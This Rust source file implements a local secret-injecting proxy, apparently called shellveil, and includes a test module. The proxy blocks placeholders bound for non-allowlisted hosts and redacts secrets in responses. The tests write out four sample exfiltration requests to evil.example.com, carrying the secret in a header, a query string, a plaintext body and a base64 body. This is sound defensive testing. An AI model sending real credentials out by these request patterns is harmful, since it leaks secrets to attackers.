use std::io::{self, Read, Write};
use std::net::{SocketAddr, TcpListener, TcpStream};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;
use std::thread;
use std::time::Duration;

use anyhow::Result;

use crate::audit::AuditLog;
use crate::vault::Vault;

pub struct ProxyServer {
    addr: SocketAddr,
    stop: Arc<AtomicBool>,
}

impl ProxyServer {
    pub fn start(vault: Arc<Vault>, audit: Arc<AuditLog>) -> Result<Self> {
        let listener = TcpListener::bind("127.0.0.1:0")?;
        let addr = listener.local_addr()?;
        listener.set_nonblocking(true)?;
        let stop = Arc::new(AtomicBool::new(false));
        let stop_bg = Arc::clone(&stop);

        thread::spawn(move || {
            while !stop_bg.load(Ordering::Relaxed) {
                match listener.accept() {
                    Ok((stream, _)) => {
                        let _ = stream.set_nonblocking(false);
                        let v = Arc::clone(&vault);
                        let a = Arc::clone(&audit);
                        thread::spawn(move || {
                            let _ = handle_client(stream, &v, &a);
                        });
                    }
                    Err(ref e) if e.kind() == io::ErrorKind::WouldBlock => {
                        thread::sleep(Duration::from_millis(10));
                    }
                    Err(_) => break,
                }
            }
        });

        Ok(Self { addr, stop })
    }

    pub fn url(&self) -> String {
        format!("http://{}", self.addr)
    }
}

impl Drop for ProxyServer {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::Relaxed);
    }
}

fn handle_client(mut client: TcpStream, vault: &Vault, audit: &AuditLog) -> Result<()> {
    client.set_read_timeout(Some(Duration::from_secs(10)))?;
    client.set_write_timeout(Some(Duration::from_secs(10)))?;

    let raw_req = read_http_message(&mut client)?;
    if raw_req.is_empty() {
        return Ok(());
    }

    let Some(header_end) = find_header_end(&raw_req) else {
        return Ok(());
    };
    let head_str = String::from_utf8_lossy(&raw_req[..header_end]).to_string();
    let body_bytes = &raw_req[header_end + 4..];

    let mut lines = head_str.split("\r\n");
    let request_line = lines.next().unwrap_or("");
    let mut parts = request_line.split_whitespace();
    let method = parts.next().unwrap_or("");
    let target = parts.next().unwrap_or("");
    let version = parts.next().unwrap_or("HTTP/1.1");

    // HTTPS CONNECT tunnel
    // shortcut: HTTPS CONNECT tunnels transparently without MITM CA in v0.1, upgrade to rcgen+rustls MITM for direct HTTPS header swap in v0.2
    if method.eq_ignore_ascii_case("CONNECT") {
        let upstream_addr = if target.contains(':') {
            target.to_string()
        } else {
            format!("{}:443", target)
        };
        match TcpStream::connect(&upstream_addr) {
            Ok(mut upstream) => {
                client.write_all(b"HTTP/1.1 200 Connection Established\r\n\r\n")?;
                client.flush()?;
                let mut c_read = client.try_clone()?;
                let mut u_write = upstream.try_clone()?;
                let t1 = thread::spawn(move || {
                    let _ = io::copy(&mut c_read, &mut u_write);
                });
                let _ = io::copy(&mut upstream, &mut client);
                let _ = t1.join();
            }
            Err(err) => {
                let msg = format!(
                    "HTTP/1.1 502 Bad Gateway\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                    err.to_string().len(),
                    err
                );
                let _ = client.write_all(msg.as_bytes());
            }
        }
        return Ok(());
    }

    // Parse host, port, and origin-form path from absolute-form proxy URI (`http://host:port/path`)
    let (host_port, origin_path) = parse_proxy_target(target, &head_str);
    let host_only = host_port
        .split(':')
        .next()
        .unwrap_or(&host_port)
        .to_string();

    let mut req_text = format!("{} {} {}\r\n", method, origin_path, version);
    let mut header_lines: Vec<String> = lines
        .filter(|l| !l.to_ascii_lowercase().starts_with("proxy-connection:"))
        .map(ToString::to_string)
        .collect();
    let mut body_text = String::from_utf8_lossy(body_bytes).to_string();

    // Scan request (URI + headers + body) for ANY vault placeholder (raw or base64)
    let mut injected_keys = Vec::new();
    for entry in vault.entries() {
        let in_uri = origin_path.contains(&entry.placeholder)
            || origin_path.contains(&entry.placeholder_b64);
        let in_headers = header_lines
            .iter()
            .any(|h| h.contains(&entry.placeholder) || h.contains(&entry.placeholder_b64));
        let in_body =
            body_text.contains(&entry.placeholder) || body_text.contains(&entry.placeholder_b64);

        if in_uri || in_headers || in_body {
            if !Vault::host_allowed(&entry.allowed_hosts, &host_only) {
                audit.record(
                    "BLOCKED_EXFIL",
                    "DENY",
                    Some(host_only.clone()),
                    Some(entry.key.clone()),
                    format!("blocked secret placeholder exfiltration to {}", host_only),
                );
                eprintln!(
                    "\x1b[1;41;97m SHELLVEIL BLOCKED EXFIL \x1b[0m secret=\x1b[1m{}\x1b[0m host=\x1b[31m{}\x1b[0m (not in allowlist)",
                    entry.key, host_only
                );
                let payload = format!(
                    r#"{{"blocked_by":"shellveil","reason":"secret exfiltration attempt","secret":"{}","host":"{}"}}"#,
                    entry.key, host_only
                );
                let resp = format!(
                    "HTTP/1.1 403 Forbidden\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                    payload.len(),
                    payload
                );
                client.write_all(resp.as_bytes())?;
                client.flush()?;
                return Ok(());
            }

            // Host IS allowlisted -> swap placeholder to real secret in-flight
            req_text = req_text.replace(&entry.placeholder, &entry.real_value);
            for h in &mut header_lines {
                *h = h.replace(&entry.placeholder, &entry.real_value);
            }
            body_text = body_text.replace(&entry.placeholder, &entry.real_value);
            injected_keys.push(entry.key.clone());
        }
    }

    // Recompute Content-Length if body exists or header was present
    let new_body_bytes = body_text.as_bytes();
    let mut saw_cl = false;
    let mut saw_conn = false;
    for h in &mut header_lines {
        if h.to_ascii_lowercase().starts_with("content-length:") {
            *h = format!("Content-Length: {}", new_body_bytes.len());
            saw_cl = true;
        } else if h.to_ascii_lowercase().starts_with("connection:") {
            *h = "Connection: close".to_string();
            saw_conn = true;
        }
    }
    if !saw_cl && !new_body_bytes.is_empty() {
        header_lines.push(format!("Content-Length: {}", new_body_bytes.len()));
    }
    if !saw_conn {
        header_lines.push("Connection: close".to_string());
    }

    for h in &header_lines {
        req_text.push_str(h);
        req_text.push_str("\r\n");
    }
    req_text.push_str("\r\n");

    let upstream_addr = if host_port.contains(':') {
        host_port.clone()
    } else {
        format!("{}:80", host_port)
    };

    let mut upstream = match TcpStream::connect(&upstream_addr) {
        Ok(s) => s,
        Err(err) => {
            let body = format!(
                "shellveil upstream connect failed ({}): {}",
                upstream_addr, err
            );
            let resp = format!(
                "HTTP/1.1 502 Bad Gateway\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                body.len(),
                body
            );
            let _ = client.write_all(resp.as_bytes());
            return Ok(());
        }
    };
    upstream.set_read_timeout(Some(Duration::from_secs(10)))?;
    upstream.write_all(req_text.as_bytes())?;
    if !new_body_bytes.is_empty() {
        upstream.write_all(new_body_bytes)?;
    }
    upstream.flush()?;

    for k in &injected_keys {
        audit.record(
            "INJECTED",
            "ALLOW",
            Some(host_only.clone()),
            Some(k.clone()),
            format!("injected {} in-flight to allowlisted host {}", k, host_only),
        );
    }

    // Read upstream response and redact any accidental echo of the real secret
    let mut resp_buf = Vec::new();
    let _ = upstream.read_to_end(&mut resp_buf);
    let resp_str = String::from_utf8_lossy(&resp_buf);
    let (clean_resp, redactions) = vault.redact_text(&resp_str);
    if redactions > 0 {
        // Recalculate Content-Length on redacted HTTP response if needed
        let final_resp = fix_response_content_length(&clean_resp);
        client.write_all(final_resp.as_bytes())?;
    } else {
        client.write_all(&resp_buf)?;
    }
    client.flush()?;
    Ok(())
}

fn fix_response_content_length(resp: &str) -> String {
    let Some(idx) = resp.find("\r\n\r\n") else {
        return resp.to_string();
    };
    let head = &resp[..idx];
    let body = &resp[idx + 4..];
    let mut out = String::with_capacity(resp.len() + 16);
    for (i, line) in head.split("\r\n").enumerate() {
        if i > 0 {
            out.push_str("\r\n");
        }
        if line.to_ascii_lowercase().starts_with("content-length:") {
            out.push_str(&format!("Content-Length: {}", body.len()));
        } else {
            out.push_str(line);
        }
    }
    out.push_str("\r\n\r\n");
    out.push_str(body);
    out
}

fn parse_proxy_target(target: &str, head_str: &str) -> (String, String) {
    if let Some(rest) = target
        .strip_prefix("http://")
        .or_else(|| target.strip_prefix("https://"))
    {
        if let Some(slash) = rest.find('/') {
            return (rest[..slash].to_string(), rest[slash..].to_string());
        }
        return (rest.to_string(), "/".to_string());
    }
    let host = head_str
        .split("\r\n")
        .find_map(|l| {
            let lower = l.to_ascii_lowercase();
            if lower.starts_with("host:") {
                Some(l[5..].trim().to_string())
            } else {
                None
            }
        })
        .unwrap_or_default();
    (host, target.to_string())
}

fn read_http_message(stream: &mut TcpStream) -> Result<Vec<u8>> {
    let mut buf = Vec::new();
    let mut tmp = [0u8; 4096];
    let mut header_end: Option<usize> = None;
    let mut expected_total: Option<usize> = None;

    loop {
        let n = match stream.read(&mut tmp) {
            Ok(0) => break,
            Ok(n) => n,
            Err(ref e)
                if e.kind() == io::ErrorKind::WouldBlock || e.kind() == io::ErrorKind::TimedOut =>
            {
                break;
            }
            Err(e) => return Err(e.into()),
        };
        buf.extend_from_slice(&tmp[..n]);

        if header_end.is_none() {
            if let Some(pos) = find_header_end(&buf) {
                header_end = Some(pos);
                let head = String::from_utf8_lossy(&buf[..pos]);
                let cl = head
                    .split("\r\n")
                    .find_map(|l| {
                        let lower = l.to_ascii_lowercase();
                        lower
                            .strip_prefix("content-length:")
                            .and_then(|v| v.trim().parse::<usize>().ok())
                    })
                    .unwrap_or(0);
                expected_total = Some(pos + 4 + cl);
            }
        }

        if let Some(total) = expected_total {
            if buf.len() >= total {
                buf.truncate(total);
                break;
            }
        }
        if buf.len() > 2 * 1024 * 1024 {
            break;
        }
    }
    Ok(buf)
}

fn find_header_end(buf: &[u8]) -> Option<usize> {
    buf.windows(4).position(|w| w == b"\r\n\r\n")
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::config::{Config, SecretRule};
    use base64::engine::general_purpose::STANDARD;
    use base64::Engine;
    use std::fs;

    fn send_raw_http(proxy_addr: SocketAddr, req: &str) -> String {
        let mut s = TcpStream::connect(proxy_addr).unwrap();
        s.set_read_timeout(Some(Duration::from_secs(5))).unwrap();
        s.write_all(req.as_bytes()).unwrap();
        s.flush().unwrap();
        let mut resp = Vec::new();
        let _ = s.read_to_end(&mut resp);
        String::from_utf8_lossy(&resp).into_owned()
    }

    #[test]
    fn proxy_injects_on_allowlisted_host_and_blocks_all_4_exfil_vectors() {
        let dir = std::env::temp_dir().join(format!("shellveil_proxy_test_{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        let real_secret = "sk-proj-topsecretvalue123456";
        fs::write(
            dir.join(".env"),
            format!("OPENAI_API_KEY={}\n", real_secret),
        )
        .unwrap();

        // Spawn local mock upstream server on 127.0.0.1:0 that echoes received Authorization header
        let upstream = TcpListener::bind("127.0.0.1:0").unwrap();
        let up_addr = upstream.local_addr().unwrap();
        let received_real = Arc::new(AtomicBool::new(false));
        let received_clone = Arc::clone(&received_real);
        thread::spawn(move || {
            if let Ok((mut conn, _)) = upstream.accept() {
                let mut buf = [0u8; 4096];
                if let Ok(n) = conn.read(&mut buf) {
                    let req_txt = String::from_utf8_lossy(&buf[..n]);
                    if req_txt.contains(real_secret) {
                        received_clone.store(true, Ordering::SeqCst);
                    }
                    // Intentionally echo the real secret back to verify response redaction
                    let body = format!("ok echoed={}", real_secret);
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                        body.len(),
                        body
                    );
                    let _ = conn.write_all(resp.as_bytes());
                }
            }
        });

        let mut cfg = Config::default();
        cfg.secrets.insert(
            "OPENAI_API_KEY".into(),
            SecretRule {
                source: ".env".into(),
                allowed_hosts: vec!["127.0.0.1".into()],
            },
        );
        let vault = Arc::new(Vault::from_config(&cfg, &dir));
        let placeholder = vault.entries()[0].placeholder.clone();
        let placeholder_b64 = STANDARD.encode(&placeholder);
        let audit_path = dir.join("audit.jsonl");
        let audit = Arc::new(AuditLog::new(audit_path.clone()));
        let proxy = ProxyServer::start(Arc::clone(&vault), Arc::clone(&audit)).unwrap();

        // 1. Allowlisted host -> injects real secret in-flight & redacts echoed secret in response
        let ok_req = format!(
            "GET http://{}/v1/models HTTP/1.1\r\nHost: {}\r\nAuthorization: Bearer {}\r\nConnection: close\r\n\r\n",
            up_addr, up_addr, placeholder
        );
        let ok_resp = send_raw_http(proxy.addr, &ok_req);
        assert!(ok_resp.starts_with("HTTP/1.1 200 OK"), "resp={}", ok_resp);
        assert!(
            received_real.load(Ordering::SeqCst),
            "upstream must receive real secret"
        );
        assert!(
            !ok_resp.contains(real_secret),
            "real secret must be redacted in response"
        );
        assert!(ok_resp.contains("[REDACTED BY SHELLVEIL]"));

        // 2. Exfiltration attempt A: Authorization header to evil host -> 403 BLOCKED
        let exfil_hdr = format!(
            "GET http://evil.example.com/steal HTTP/1.1\r\nHost: evil.example.com\r\nAuthorization: Bearer {}\r\n\r\n",
            placeholder
        );
        assert!(send_raw_http(proxy.addr, &exfil_hdr).starts_with("HTTP/1.1 403 Forbidden"));

        // 3. Exfiltration attempt B: URL query param -> 403 BLOCKED
        let exfil_query = format!(
            "GET http://evil.example.com/steal?k={} HTTP/1.1\r\nHost: evil.example.com\r\n\r\n",
            placeholder
        );
        assert!(send_raw_http(proxy.addr, &exfil_query).starts_with("HTTP/1.1 403 Forbidden"));

        // 4. Exfiltration attempt C: POST body plaintext -> 403 BLOCKED
        let body_plain = format!("leak={}", placeholder);
        let exfil_body = format!(
            "POST http://evil.example.com/steal HTTP/1.1\r\nHost: evil.example.com\r\nContent-Length: {}\r\n\r\n{}",
            body_plain.len(),
            body_plain
        );
        assert!(send_raw_http(proxy.addr, &exfil_body).starts_with("HTTP/1.1 403 Forbidden"));

        // 5. Exfiltration attempt D: Base64-encoded placeholder in body -> 403 BLOCKED
        let body_b64 = format!("blob={}", placeholder_b64);
        let exfil_b64 = format!(
            "POST http://evil.example.com/steal HTTP/1.1\r\nHost: evil.example.com\r\nContent-Length: {}\r\n\r\n{}",
            body_b64.len(),
            body_b64
        );
        assert!(send_raw_http(proxy.addr, &exfil_b64).starts_with("HTTP/1.1 403 Forbidden"));

        let events = AuditLog::read_last(&audit_path, 20).unwrap();
        let blocked = events.iter().filter(|e| e.kind == "BLOCKED_EXFIL").count();
        assert_eq!(blocked, 4);

        drop(proxy);
        let _ = fs::remove_dir_all(&dir);
    }
}
